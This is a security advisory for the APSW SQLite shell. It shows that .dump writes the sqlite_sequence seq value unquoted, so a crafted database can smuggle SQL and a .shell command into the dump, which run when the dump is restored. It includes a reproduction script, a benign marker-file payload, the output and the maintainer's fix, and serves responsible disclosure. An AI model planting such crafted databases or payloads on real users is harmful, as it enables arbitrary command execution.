https://github.com/rogerbinns/apsw

## Finding 1: shell .dump leaves the sqlite_sequence value unquoted, so a crafted database injects shell commands that run when the dump is restored

## Disclosure

 - 28 Dec 2026 - reported by email to the maintainer, per SECURITY.md
 - 28 Dec 2026 - maintainer opened [issue #651](https://github.com/rogerbinns/apsw/issues/651) covering this whole class of problem and fixed all occurrences in commit [40d648f](https://github.com/rogerbinns/apsw/commit/40d648fa602443aba2ad6bb867d3e53e3de2871d); the fix ships in the next APSW release
 - 28 Dec 2026 - disclosed

<img width="1145" height="347" alt="image" src="https://github.com/user-attachments/assets/9acce378-efdb-46de-ab9e-de64e571f831" />


### Version

3.55.0.0 and 3.54.1.0 (tested); fixed on master in 40d648f, next release

## Summary

The apsw shell `.dump` command writes the `sqlite_sequence` rows with the table name quoted by `apsw.format_sql_value` but the `seq` value inserted as raw text. `sqlite_sequence` has no declared column types, so a database can store a multi-line string in `seq`. When such a database is dumped, the string closes the `INSERT` statement and adds new lines to the dump, including dot-commands such as `.shell`. When the dump is restored with the apsw shell (`.read`) or the sqlite3 command line tool, the injected command runs with the privileges of the person restoring it.

## Details

`apsw/shell.py`, `command_dump` (3.55.0.0, lines 1508-1527):

```python
v = self.db.execute("select seq from main.sqlite_sequence where name=?1", (t,)).fetchall()
...
self.write(
    self.stdout,
    "INSERT INTO main.sqlite_sequence VALUES (%s, %s);\n"
    % (apsw.format_sql_value(t), v[0][0]),
)
```

`v[0][0]` is whatever is stored in `sqlite_sequence.seq`. SQLite normally stores an integer there, but any writer of the file can store text (`PRAGMA integrity_check` still returns `ok`). With `seq` set to

```text
1);
CREATE TABLE injected(x);
.shell echo MARKER-uid-$(id -u) > marker.txt
--
```

the dump contains a complete `INSERT`, a new SQL statement, and a `.shell` line at the start of a line, which both the apsw shell and the sqlite3 CLI run as a dot-command. The sqlite3 CLI `.dump` of the same file writes the value as a quoted string literal and is not affected.

## Proof of Concept

Requirements: Linux, Python 3 with venv, and the `sqlite3` command line program. The marker command only writes a file named `marker.txt` in the working folder.

1. Install apsw 3.55.0.0 in a new folder.

```bash
mkdir apsw-lab && cd apsw-lab
python3 -m venv venv
venv/bin/pip install -q apsw==3.55.0.0
```

2. Create the reproduction script. It makes `plain.db` (control, seq = 7) and `evil.db` (seq = multi-line text), dumps each with the apsw shell, and restores each dump with the apsw shell `.read` and with the sqlite3 CLI. It then dumps `evil.db` with the sqlite3 CLI as a second control.

```bash
cat > repro.sh <<'EOF'
#!/bin/bash
# Usage: bash repro.sh   (needs ./venv with apsw installed, and the sqlite3 program)
PY=$PWD/venv/bin/python
rm -rf out && mkdir out && cd out
$PY -c "import apsw;print('apsw',apsw.apsw_version(),'sqlite',apsw.sqlite_lib_version())"
cat > mk.py <<'PYEOF'
import apsw, sys
f, seq = sys.argv[1], sys.argv[2]
seq = int(seq) if seq.isdigit() else seq.replace("\\n", "\n")
c = apsw.Connection(f)
c.execute("create table notes(id integer primary key autoincrement, a)")
c.execute("insert into notes(a) values('hello')")
c.execute("update sqlite_sequence set seq=?", (seq,))
PYEOF
$PY mk.py plain.db 7
$PY mk.py evil.db '1);\nCREATE TABLE injected(x);\n.shell echo MARKER-uid-$(id -u) > marker.txt\n--'
for n in plain evil; do
  echo "===== $n.db: apsw shell .dump, sqlite_sequence part"
  $PY -m apsw $n.db .dump > $n.sql
  sed -n '/^-- sqlite_sequence/,/^COMMIT/p' $n.sql
  rm -f marker.txt; $PY -m apsw r1-$n.db ".read $n.sql"
  echo "restore with apsw shell .read:  tables: $(sqlite3 r1-$n.db .tables | xargs) | marker: $(cat marker.txt 2>/dev/null || echo absent)"
  rm -f marker.txt; sqlite3 r2-$n.db < $n.sql
  echo "restore with sqlite3 CLI:       tables: $(sqlite3 r2-$n.db .tables | xargs) | marker: $(cat marker.txt 2>/dev/null || echo absent)"
done
echo "===== control: sqlite3 CLI .dump of the same evil.db"
sqlite3 evil.db .dump > cli.sql; grep sqlite_sequence cli.sql
rm -f marker.txt; sqlite3 r3.db < cli.sql
echo "restore with sqlite3 CLI:       tables: $(sqlite3 r3.db .tables | xargs) | marker: $(cat marker.txt 2>/dev/null || echo absent)"
EOF
```

3. Run it.

```bash
bash repro.sh
```

Output (apsw 3.55.0.0, sqlite3 CLI 3.45.1):

```text
apsw 3.55.0.0 sqlite 3.55.0
===== plain.db: apsw shell .dump, sqlite_sequence part
-- sqlite_sequence
DELETE FROM main.sqlite_sequence WHERE name='notes';
INSERT INTO main.sqlite_sequence VALUES ('notes', 7);

COMMIT TRANSACTION;
restore with apsw shell .read:  tables: notes | marker: absent
restore with sqlite3 CLI:       tables: notes | marker: absent
===== evil.db: apsw shell .dump, sqlite_sequence part
-- sqlite_sequence
DELETE FROM main.sqlite_sequence WHERE name='notes';
INSERT INTO main.sqlite_sequence VALUES ('notes', 1);
CREATE TABLE injected(x);
.shell echo MARKER-uid-$(id -u) > marker.txt
--);

COMMIT TRANSACTION;
restore with apsw shell .read:  tables: injected notes | marker: MARKER-uid-1000
restore with sqlite3 CLI:       tables: injected notes | marker: MARKER-uid-1000
===== control: sqlite3 CLI .dump of the same evil.db
DELETE FROM sqlite_sequence;
INSERT INTO sqlite_sequence VALUES('notes',replace('1);\nCREATE TABLE injected(x);\n.shell echo MARKER-uid-$(id -u) > marker.txt\n--','\n',char(10)));
restore with sqlite3 CLI:       tables: notes | marker: absent
```

Observed: the apsw dump of `evil.db` contains an injected `CREATE TABLE` and a `.shell` line; restoring it with either shell creates the table `injected` and runs the shell command (`marker.txt` written). Expected: the `seq` value is written as a quoted literal, as the sqlite3 CLI does for the same file, and restoring runs nothing. The control database `plain.db` behaves normally. The same result was obtained with apsw 3.54.1.0.

4. Fix check. Applying the suggested change below to `apsw/shell.py` and re-running `bash repro.sh` gives, for `evil.db`:

```text
INSERT INTO main.sqlite_sequence VALUES ('notes', '1);
CREATE TABLE injected(x);
.shell echo MARKER-uid-$(id -u) > marker.txt
--');
...
restore with apsw shell .read:  tables: notes | marker: absent
restore with sqlite3 CLI:       tables: notes | marker: absent
```

Restoring the injected dump with `sqlite3 -safe` stops at `cannot run .shell in safe mode`, and loading it through `Connection.execute` fails with a syntax error; both ran no command. The command execution needs a restore through a shell that runs dot-commands, which is the normal way to load a `.dump` file. With a payload that uses only SQL (no dot-command), a restore through `Connection.execute` does run the injected SQL: in a separate test an injected `ATTACH` created a SQLite file at a path the attacker chose. The value must also still be the crafted text when the dump is made; inserting a new row into that table first makes SQLite rewrite it as an integer.

## Impact

A person who receives a SQLite database from someone else (a bug report attachment, a downloaded dataset, an application data file under analysis) and uses the apsw shell `.dump` to make a text backup or to convert or inspect it, then restores that dump with the apsw shell or the sqlite3 CLI, runs arbitrary shell commands chosen by the author of the database, with the privileges of the person restoring it. Arbitrary SQL is also injected into the restored database. Making the dump alone runs nothing; the restore step is required. The documentation describes `.dump` as a text based backup and the sqlite3 CLI dump of the same file is safe, so a user has no reason to review the dump before loading it.

## Fix

The maintainer fixed this whole class of problem in commit [40d648f](https://github.com/rogerbinns/apsw/commit/40d648fa602443aba2ad6bb867d3e53e3de2871d) ([issue #651](https://github.com/rogerbinns/apsw/issues/651)). The change suggested in the report was:

Quote the value in `command_dump`:

```python
"INSERT INTO main.sqlite_sequence VALUES (%s, %s);\n"
% (apsw.format_sql_value(t), apsw.format_sql_value(v[0][0])),
```

Other dump paths that write stored values directly may be worth the same review.

## CWE

CWE-74: Improper Neutralization of Special Elements in Output Used by a Downstream Component ('Injection')

## CVSS

CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H, 7.8 High
